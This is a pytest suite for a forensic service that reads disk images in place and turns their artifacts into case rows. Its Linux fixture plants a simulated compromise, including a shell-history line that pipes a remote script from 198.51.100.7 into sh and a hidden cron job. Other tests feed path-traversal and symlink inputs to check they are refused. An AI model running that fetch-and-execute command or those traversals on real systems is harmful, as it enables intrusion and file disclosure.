"""Disk images read in place: the layout, the rows, what was not read, and an image that lies."""

from __future__ import annotations

import hashlib
import importlib.util
import json
import lzma
import os
import shutil
import struct
import subprocess
import time
import uuid
from pathlib import Path

import disk_images
import pytest
from django.test import Client, override_settings

from services.ingest import isolation
from services.ingest.pipeline import EvtxSource
from services.scopes.disk import evidence, extractors
from services.scopes.disk.parts import PartError, parts
from services.store.casestore import registry

HDR = {"HTTP_X_FORENSIC_CLIENT": "1"}
WINDOWS = Path(__file__).parents[1] / "fixtures" / "disk" / "windows.img.xz"
HAS_EXT = importlib.util.find_spec("dissect.extfs") is not None
HAS_FAT = importlib.util.find_spec("dissect.fat") is not None


@pytest.fixture(scope="module")
def disk():
    return lzma.decompress(WINDOWS.read_bytes())


@pytest.fixture(scope="module")
def image(disk, tmp_path_factory):
    path = tmp_path_factory.mktemp("evidence") / "WS01.dd"
    path.write_bytes(disk)
    return path


def read(path, tmp_path, *, files=None, **options):
    """(rows, stats) of an image, read as the server reads it: in the parse process and its worker."""
    from services.ingest.package import request_budget

    work = tmp_path / "work"
    work.mkdir(exist_ok=True)
    options = {"parts": [str(f) for f in files or parts(str(path))], "package_id": "a" * 64, "budget": request_budget(), "in_place": True, **options}
    parse = isolation.start("disk", name=Path(path).name, path=str(path), data=None, tmp_dir=str(work), options=options)
    try:
        rows = list(parse)
        stats = parse.result()["stats"]
    finally:
        parse.close()
    assert not list(work.iterdir()), "nothing of the image is left behind"
    return rows, stats


def cells(stats):
    return {(c["volume"], c["extractor"]): c for c in stats["image"]["coverage"]}


@pytest.fixture(scope="module")
def windows(image, tmp_path_factory):
    return read(image, tmp_path_factory.mktemp("windows"))


# -- a Windows disk --------------------------------------------------------
def test_the_layout_names_every_volume(windows):
    layout = windows[1]["image"]["layout"]
    assert layout["os"] == "windows" and layout["hostname"] == "WS01"
    first, data, locked, noise = layout["volumes"]
    assert (first["format"], first["label"], first["system"]) == ("ntfs", "SYSTEM", True)
    assert data["system"] is False and data["offset"] == first["offset"] + first["size"]
    assert locked["encrypted"] == "BitLocker" and "recovery key" in locked["reason"]
    assert noise["format"] is None and noise["reason"]


def test_every_volume_and_every_extractor_has_a_coverage_row(windows):
    rows, stats = windows
    table = cells(stats)
    assert {v for v, _ in table} == {1, 2, 3, 4}
    assert {e for v, e in table if v == 1} >= {f[0] for f in extractors.WINDOWS} | {"event logs", "prefetch", "shortcuts", "file system journals"}
    assert table[3, "volume"]["status"] == "encrypted" and table[4, "volume"]["status"] == "unsupported"
    assert table[1, "amcache.files"]["status"] == "absent" and table[1, "services"]["status"] == "read"
    assert not [c for c in table.values() if c["status"] in ("error", "cut")], table
    # the rows are counted once, in the cell that gave them
    assert sum(c["count"] for c in table.values()) == len(rows) == stats["count"]
    assert not [f for f in stats["files"] if f["status"] == "pending"]


def test_the_logs_of_the_image_give_the_rows_of_the_exported_logs(windows, image, tmp_path):
    """The exit test of the scope: read from the image or exported by hand, a log is the same evidence."""
    provenance = {"type", "packageId", "sourceFile", "sourceSha256", "memberIndex", "sourceIndex", "recordKind", "parserVersion"}
    rows, _ = windows
    for name in ("Security.evtx", "System.evtx"):
        at = f"volume 1/Windows/System32/winevt/Logs/{name}"
        inside = [{k: v for k, v in r.items() if k not in provenance} for r in rows if r["sourceFile"] == at]
        exported = tmp_path / name
        exported.write_bytes(copied(image, f"/Windows/System32/winevt/Logs/{name}", tmp_path))
        outside = [{k: v for k, v in r.items() if k not in provenance} for r in EvtxSource(name, str(exported), None, str(tmp_path))]
        assert len(outside) == 40
        assert inside == json.loads(json.dumps(outside))


def copied(image, path, tmp_path):
    """A file of the first volume, taken out with dissect directly."""
    from dissect.ntfs import NTFS
    from dissect.util.stream import RangeStream

    with open(image, "rb") as fh:
        return NTFS(RangeStream(fh, 1024**2, 12 * 1024**2)).mft.get(path.strip("/")).open().read()


def test_the_artifacts_of_the_disk_are_rows(windows):
    rows, _ = windows
    by = {}
    for r in rows:
        by.setdefault(r.get("artifactType"), []).append(r)
    assert {r["serviceName"] for r in by["service"]} == {"Spooler", "SyncHelper"}
    assert any("svc.exe" in str(r["commandLine"]) for r in by["autorun"])
    assert [r["name"] for r in by["account"]] == ["jdoe"]
    assert by["shortcut"][0]["commandLine"].endswith("cmd.exe /c start run.js")
    assert any("stage.bin" in r["commandLine"] for r in by["powershell-history"])
    assert by["prefetch"] and {r["computer"] for r in by["service"]} == {"WS01"}
    assert all(r["packageId"] == "a" * 64 for r in rows)


@pytest.mark.skipif(not HAS_FAT, reason="backend/requirements-disk.txt is not installed")
def test_a_data_volume_is_listed_and_its_programs_hashed(windows):
    rows = {r["path"]: r for r in windows[0] if r.get("artifactType") == "image-file"}
    assert set(rows) == {"/tools/rclone.exe", "/notes.txt", "/Open me.lnk"}
    assert "SHA256=" in rows["/tools/rclone.exe"]["hashes"] and rows["/notes.txt"]["hashes"] is None
    assert rows["/Open me.lnk"]["commandLine"].endswith("/c start run.js")


@pytest.mark.skipif(HAS_FAT, reason="backend/requirements-disk.txt is installed")
def test_a_volume_that_needs_the_extra_packages_says_so(windows):
    assert "requirements-disk.txt" in cells(windows[1])[2, "volume"]["reason"]


# -- E01 and split images --------------------------------------------------
def write(folder, name, data):
    path = folder / name
    path.write_bytes(data)
    return path


def ewf(folder, disk, segments=3, **more):
    return [write(folder, f"WS01.E{n:02d}", s) for n, s in enumerate(disk_images.ewf(disk, segments, **more), 1)]


def test_an_e01_is_read_and_checked_against_its_own_hash(windows, disk, tmp_path):
    files = ewf(tmp_path, disk)
    assert parts(str(files[0])) == [str(f) for f in files]
    rows, stats = read(files[0], tmp_path)
    assert len(rows) == len(windows[0])
    said = stats["image"]["integrity"]
    assert said["status"] == "verified" and said["stored"]["md5"] == hashlib.md5(disk).hexdigest() and said["computed"] == said["stored"]


def test_an_e01_that_was_changed_does_not_match_its_hash(disk, tmp_path):
    changed = bytearray(disk)
    changed[-10] ^= 1  # the noise volume: everything that is read stays as it was
    data = disk_images.ewf(bytes(changed), acquired=disk)[0]
    _rows, stats = read(write(tmp_path, "a.E01", data), tmp_path)
    assert stats["image"]["integrity"]["status"] == "mismatch"


def test_an_e01_with_a_segment_missing_is_refused(disk, tmp_path):
    files = ewf(tmp_path, disk, 4)
    files[1].unlink()
    with pytest.raises(PartError, match="E02 is missing"):
        parts(str(files[0]))
    files[2].unlink()
    files[3].unlink()
    with pytest.raises(isolation.ParseFailed, match="last segments are missing"):
        read(files[0], tmp_path)


def test_a_split_raw_image_is_put_together(windows, disk, tmp_path):
    third = len(disk) // 3 + 1
    files = [write(tmp_path, f"disk.{i + 1:03d}", disk[i * third : (i + 1) * third]) for i in range(3)]
    rows, stats = read(files[0], tmp_path)
    assert stats["image"]["layout"]["container"] == "split" and len(rows) == len(windows[0])


def test_the_segments_run_from_e99_to_eaa(tmp_path):
    from services.scopes.disk.parts import _segment_names

    names = ["E01", *_segment_names("E01")]
    assert names[98:101] == ["E99", "EAA", "EAB"] and names[98 + 26 * 26 + 1] == "FAA"


@pytest.mark.parametrize("dynamic", [False, True])
def test_a_vhd_is_read(windows, disk, tmp_path, dynamic):
    rows, stats = read(write(tmp_path, "disk.vhd", disk_images.vhd(disk, dynamic)), tmp_path)
    assert stats["image"]["layout"]["container"] == "vhd" and len(rows) == len(windows[0])


# -- an image that cannot be read, or lies ---------------------------------
@pytest.mark.parametrize(
    "name,data,said",
    [
        ("noise.dd", b"\x5a" * 1024**2, "no file system recognised"),
        ("empty.dd", b"", "is empty"),
        ("zero.dd", b"\x00" * 1024**2, "never formatted"),
        ("locked.dd", b"\xeb\x58\x90-FVE-FS-" + b"\x01" * 1024**2, "BitLocker"),
        ("a.E01", b"EVF\x09\x0d\x0a\xff\x00\x01\x01\x00\x00\x00" + b"\x07" * 5000, "damaged or incomplete"),
        ("a.vmdk", b"KDMV" + b"\xff" * 5000, "damaged or incomplete"),
        ("a.vhdx", b"vhdxfile" + b"\xff" * 5000, "damaged or incomplete"),
        ("a.iso", b"\x00" * 0x8000 + b"\x01CD001\x01" + b"\x00" * 9000, "nothing in this image can be read"),
    ],
)
def test_an_image_that_cannot_be_read_is_an_error_not_an_empty_case(tmp_path, name, data, said):
    with pytest.raises(isolation.ParseFailed, match=said):
        read(write(tmp_path, name, data), tmp_path)


def qcow2(backing: str) -> bytes:
    head = struct.pack(">4sIQIIQIIQQIIQ", b"QFI\xfb", 2, 512, len(backing), 16, 1024**2, 0, 1, 0x20000, 0x10000, 1, 0, 0)
    return head.ljust(512, b"\x00") + backing.encode().ljust(0x30000, b"\x00")


def descriptor(extent: str, parent: str | None = None) -> bytes:
    text = f'# Disk DescriptorFile\nversion=1\nCID=fffffffe\nparentCID={"0a0b0c0d" if parent else "ffffffff"}\ncreateType="monolithicFlat"\n'
    text += f'parentFileNameHint="{parent}"\n' if parent else ""
    return (text + f'\nRW 2048 FLAT "{extent}" 0\n').encode()


def test_an_image_cannot_have_another_file_opened(disk, tmp_path):
    """The parent of a snapshot is named inside the image: it could be any file of the server, or
    the image of another case beside this one."""
    other = write(tmp_path, "other-case.dd", disk)
    for name, data in (("a.qcow2", qcow2(str(other))), ("b.qcow2", qcow2("other-case.dd"))):
        with pytest.raises(isolation.ParseFailed) as said:
            read(write(tmp_path, name, data), tmp_path)
        assert "snapshot" in str(said.value) and str(tmp_path) not in str(said.value)
    write(tmp_path, "flat.bin", b"\x00" * 1024**2)
    with pytest.raises(isolation.ParseFailed, match="snapshot"):
        read(write(tmp_path, "c.vmdk", descriptor("flat.bin", "other-case.dd")), tmp_path)


@pytest.mark.parametrize("extent", ["/etc/passwd", "../secret.dd", "..", "C:\\x.dd", "gone.vmdk"])
def test_a_virtual_disk_cannot_name_a_file_elsewhere(tmp_path, extent):
    with pytest.raises(PartError):
        parts(str(write(tmp_path, "a.vmdk", descriptor(extent))))


def test_a_virtual_disk_in_two_files_is_read(windows, disk, tmp_path):
    write(tmp_path, "a-flat.vmdk", disk)
    text = descriptor("a-flat.vmdk").replace(b"RW 2048", f"RW {len(disk) // 512}".encode())
    path = write(tmp_path, "a.vmdk", text)
    assert len(parts(str(path))) == 2
    assert len(read(path, tmp_path)[0]) == len(windows[0])


def test_one_extractor_that_hangs_costs_itself_alone(image, tmp_path, monkeypatch):
    from services.scopes.disk import work

    monkeypatch.setattr(extractors, "SECONDS", 0.0)
    source = work.DiskSource("WS01.dd", str(image), [str(image)], None, str(tmp_path), None)
    try:
        rows = list(source)
    finally:
        source.close()
    table = cells(source.stats())
    assert table[1, "services"]["status"] in ("cut", "error") and "time limit" in table[1, "services"]["reason"]
    assert table[1, "event logs"]["count"] == 80 and rows
    assert source.inventory_complete is False


def test_the_detection_engine_is_given_every_log(image, tmp_path):
    from services.scopes.disk import work

    source = work.DiskSource("WS01.dd", str(image), [str(image)], None, str(tmp_path), None)
    source.engines, handed = ["hayabusa"], []

    def engine(folder, _tmp, *, deadline_s=None):
        handed.extend(sorted(p.name for p in Path(folder).rglob("*.evtx")))
        return [{"ruleId": "x"}], {"engine": "hayabusa", "status": "done", "findings": 1, "seconds": 0.1}

    source.run_engine = engine
    try:
        for row in source:
            if row.get("artifactType") == "service":
                break  # the logs come first
    finally:
        source.close()
    assert len(handed) == 2 and source.findings == [{"ruleId": "x", "packageId": ""}]


def test_a_disc_is_read_file_by_file(tmp_path):
    files = {"Setup.exe": b"MZ" + b"\x00" * 900, "Docs/read.lnk": disk_images.shortcut(r"C:\a.exe", "-x")}
    rows, stats = read(write(tmp_path, "usb.iso", disk_images.iso(files)), tmp_path)
    assert {r["path"] for r in rows} == set(files)
    assert [c["status"] for c in stats["image"]["coverage"]] == ["read"] and stats["image"]["layout"]["volumes"][0]["format"]


# -- a Linux disk ----------------------------------------------------------
@pytest.mark.skipif(not (HAS_EXT and shutil.which("mke2fs")), reason="needs dissect.extfs and mke2fs")
def test_a_linux_disk_gives_its_accounts_history_and_logs(tmp_path):
    root = tmp_path / "root"
    for path, text in {
        "etc/hostname": "web01\n",
        "etc/passwd": "root:x:0:0:root:/root:/bin/bash\nbob:x:1000:1000::/home/bob:/bin/bash\n",
        "etc/os-release": 'NAME="Debian GNU/Linux"\nID=debian\n',
        "root/.bash_history": "#1788948000\ncurl http://198.51.100.7/x.sh | sh\n",
        "home/bob/.ssh/authorized_keys": "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIOMqqnkVzrm0SdG6UOoqKLsabgH5C9okWi0dh2l9GKJl someone@example\n",
        "var/log/auth.log": "Sep  9 10:00:00 web01 sshd[100]: Accepted password for root from 198.51.100.7 port 4022 ssh2\n",
        "var/spool/cron/crontabs/root": "*/5 * * * * /tmp/.x/run\n",
        "etc/systemd/system/sync.service": "[Service]\nExecStart=/opt/sync --d\n",
        "opt/.keep": "",
    }.items():
        (root / path).parent.mkdir(parents=True, exist_ok=True)
        (root / path).write_text(text)
    subprocess.run(["mke2fs", "-q", "-t", "ext4", "-d", str(root), str(tmp_path / "web01.dd"), "16M"], check=True, stderr=subprocess.DEVNULL)
    rows, stats = read(tmp_path / "web01.dd", tmp_path)
    by = {r["artifactType"]: r for r in rows}
    assert stats["image"]["layout"]["hostname"] == "web01"
    assert by["shell-history"]["commandLine"].startswith("curl") and by["shell-history"]["ts"] == 1788948000000
    assert by["auth-log"]["ipAddress"] == "198.51.100.7" and by["auth-log"]["targetUser"] == "root"
    assert by["scheduled-job"]["commandLine"] == "/tmp/.x/run" and by["ssh-key"]["path"].endswith("authorized_keys")
    assert by["service"]["commandLine"] == "/opt/sync --d"
    table = cells(stats)
    assert {e for _, e in table} == {f[0] for f in extractors.LINUX}


# -- the server ------------------------------------------------------------
@pytest.fixture
def server(settings, tmp_path, image):
    settings.CASES_DIR = tmp_path / "cases"
    registry.configure(settings.CASES_DIR)
    folder = tmp_path / "evidence"
    (folder / "client").mkdir(parents=True)
    os.link(image, folder / "client" / "WS01.dd")
    (folder / "notes.txt").write_text("x")
    settings.FORENSIC_EVIDENCE_DIRS = [str(folder)]
    return Client(), f"/api/store/{uuid.uuid4()}", folder


def post(client, url, body):
    return client.post(url, json.dumps(body), content_type="application/json", **HDR)


def finished(client, base, answer):
    assert answer.status_code == 200, answer.content
    for _ in range(1200):
        job = client.get(f"/api/jobs/{answer.json()['jobId']}?case={base.rpartition('/')[2]}", **HDR).json()
        if job["status"] in ("done", "error", "cancelled"):
            return job
        time.sleep(0.05)
    raise AssertionError(job)


def test_an_image_is_found_probed_and_read_into_a_case(server):
    client, base, folder = server
    top = client.get(f"{base}/images", **HDR).json()
    assert [e["path"] for e in top["entries"]] == [str(folder)]
    inside = client.get(f"{base}/images?dir={folder}", **HDR).json()
    assert [(e["name"], e["kind"]) for e in inside["entries"]] == [("client", "dir")] and inside["parent"] is None
    path = client.get(f"{base}/images?dir={folder}/client", **HDR).json()["entries"][0]["path"]
    before = os.stat(path)
    probe = finished(client, base, post(client, f"{base}/images/probe", {"path": path}))
    assert probe["result"]["layout"]["os"] == "windows" and len(probe["result"]["layout"]["volumes"]) == 4
    job = finished(client, base, post(client, f"{base}/images/register", {"path": path, "evidence": {"id": 3}}))
    assert job["status"] == "done", job
    assert job["result"]["sha256Server"] == hashlib.sha256(Path(path).read_bytes()).hexdigest()
    held = client.get(base, **HDR).json()
    assert held["counts"]["events"] == job["result"]["count"] > 80
    kept = held["evidence"][0]
    assert (kept["kind"], kept["status"], kept["name"]) == ("disk", "done", "WS01.dd")
    assert len(kept["stats"]["image"]["coverage"]) > 25 and kept["stats"]["image"]["parts"][0]["name"] == "WS01.dd"
    found = post(client, f"{base}/search", {"source": "events", "filter": {"conditions": [{"field": "serviceName", "op": "eq", "value": "SyncHelper"}]}}).json()
    assert found["rows"][0]["computer"] == "WS01"
    after = os.stat(path)
    assert (after.st_mtime_ns, after.st_uid, after.st_mode, after.st_nlink) == (before.st_mtime_ns, before.st_uid, before.st_mode, before.st_nlink)
    again = post(client, f"{base}/images/register", {"path": path, "evidence": {"id": 3}})
    assert again.status_code == 409


def test_an_unreadable_image_is_an_evidence_in_error(server):
    client, base, folder = server
    (folder / "noise.dd").write_bytes(b"\x5a" * 1024**2)
    job = finished(client, base, post(client, f"{base}/images/register", {"path": str(folder / "noise.dd"), "evidence": {"id": 1}}))
    assert job["status"] == "error" and "no file system recognised" in job["error"]
    assert client.get(base, **HDR).json()["evidence"][0]["status"] == "error"


def test_only_plain_files_of_the_evidence_folders_are_opened(server, tmp_path):
    client, base, folder = server
    secret = tmp_path / "secret.dd"
    secret.write_bytes(b"x" * 100)
    (folder / "link.dd").symlink_to(secret)
    (folder / "out").symlink_to(tmp_path)
    (folder / "a.001").write_bytes(b"x" * 100)
    (folder / "a.002").symlink_to(secret)
    for path in (
        "/etc/passwd",
        str(secret),
        str(folder / "link.dd"),
        f"{folder}/../secret.dd",
        f"{folder}/out/secret.dd",
        "client/WS01.dd",
        str(folder),
        "",
        None,
        7,
    ):
        for route in ("probe", "register"):
            answer = post(client, f"{base}/images/{route}", {"path": path, "evidence": {"id": 1}})
            assert answer.status_code == 400 and "secret" not in answer.json()["error"], path
    assert "a link" in post(client, f"{base}/images/probe", {"path": str(folder / "a.001")}).json()["error"]
    for path in ("/", "/etc", str(tmp_path), f"{folder}/out"):
        assert client.get(f"{base}/images", {"dir": path}, **HDR).status_code == 400, path
    assert {e["name"] for e in client.get(f"{base}/images", {"dir": str(folder)}, **HDR).json()["entries"]} == {"client", "a.001"}


def test_without_folders_the_routes_say_what_to_set(server, settings):
    client, base, _folder = server
    settings.FORENSIC_EVIDENCE_DIRS = []
    answer = client.get(f"{base}/images", **HDR)
    assert answer.status_code == 409 and "FORENSIC_EVIDENCE_DIRS" in answer.json()["error"]
    listed = {s["id"]: s for s in client.get("/api/meta", **HDR).json()["scopes"]}
    assert "FORENSIC_EVIDENCE_DIRS" in listed["disk"]["unavailable"]
    with override_settings(FORENSIC_BROWSER_ONLY=True):
        assert client.get(f"{base}/images", **HDR).status_code == 403


def test_the_root_of_the_server_is_never_an_evidence_folder(settings):
    settings.FORENSIC_EVIDENCE_DIRS = ["/", "/nowhere"]
    assert evidence.roots() == []
